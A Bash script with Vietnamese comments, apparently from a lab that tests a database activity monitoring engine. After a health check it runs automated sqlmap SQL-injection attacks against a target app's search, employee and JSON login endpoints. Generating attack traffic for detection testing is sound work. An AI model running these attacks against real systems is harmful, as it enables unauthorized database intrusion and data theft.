#!/bin/bash
# ============================================================
# run_sqlmap.sh  –  Tự động tấn công vào target-app
# Bắt buộc set TARGET_IP qua env (docker-compose đã làm).
# ============================================================

if [ -z "${TARGET_IP}" ]; then
  echo "[X]  TARGET_IP chưa được set."
  echo "    Chạy:  docker compose run --rm -e TARGET_IP=<ip> dam-attacker"
  exit 1
fi

SERVER_IP="${TARGET_IP}"
SERVER_PORT="${TARGET_PORT:-5001}"
BASE="http://${SERVER_IP}:${SERVER_PORT}"

# Health check trước khi tấn công
echo "[HEALTH]  Health check $BASE/health ..."
if ! curl -fsS --max-time 5 "$BASE/health" >/dev/null; then
  echo "[X]  Không thấy target-app tại $BASE — kiểm tra IP/port/firewall."
  exit 2
fi
echo "[OK]  Target sống."

echo "╔══════════════════════════════════════════╗"
echo "║  DAM Attacker  –  SQLMap Auto-Attack     ║"
echo "╚══════════════════════════════════════════╝"
echo ""
echo "  Target: $BASE"
echo ""

echo ""
echo "══════════════════════════════════════════"
echo "  PHASE 1 – GET /search?name=  (error-based + UNION)"
echo "══════════════════════════════════════════"
sqlmap \
  -u "$BASE/search?name=1" \
  --batch \
  --level=3 \
  --risk=2 \
  --technique=BEUST \
  --dbms=mysql \
  --output-dir=/attack/output/phase1 \
  --flush-session

echo ""
echo "══════════════════════════════════════════"
echo "  PHASE 2 – GET /employee/<id>  (numeric)"
echo "══════════════════════════════════════════"
sqlmap \
  -u "$BASE/employee/1*" \
  --batch \
  --level=3 \
  --risk=2 \
  --technique=BEUST \
  --dbms=mysql \
  --output-dir=/attack/output/phase2 \
  --flush-session

echo ""
echo "══════════════════════════════════════════"
echo "  PHASE 3 – POST /login  (JSON body)"
echo "══════════════════════════════════════════"
sqlmap \
  -u "$BASE/login" \
  --data='{"username":"*","password":"test"}' \
  -H "Content-Type: application/json" \
  --ignore-code=401 \
  --batch \
  --level=3 \
  --risk=2 \
  --technique=BEUST \
  --dbms=mysql \
  --output-dir=/attack/output/phase3 \
  --flush-session

echo ""
echo "╔══════════════════════════════════════════╗"
echo "║  Tấn công hoàn tất.                      ║"
echo "║  Quay lại máy Server chạy:               ║"
echo "║    python3 dam_engine.py                 ║"
echo "║    python3 dashboard.py                  ║"
echo "╚══════════════════════════════════════════╝"
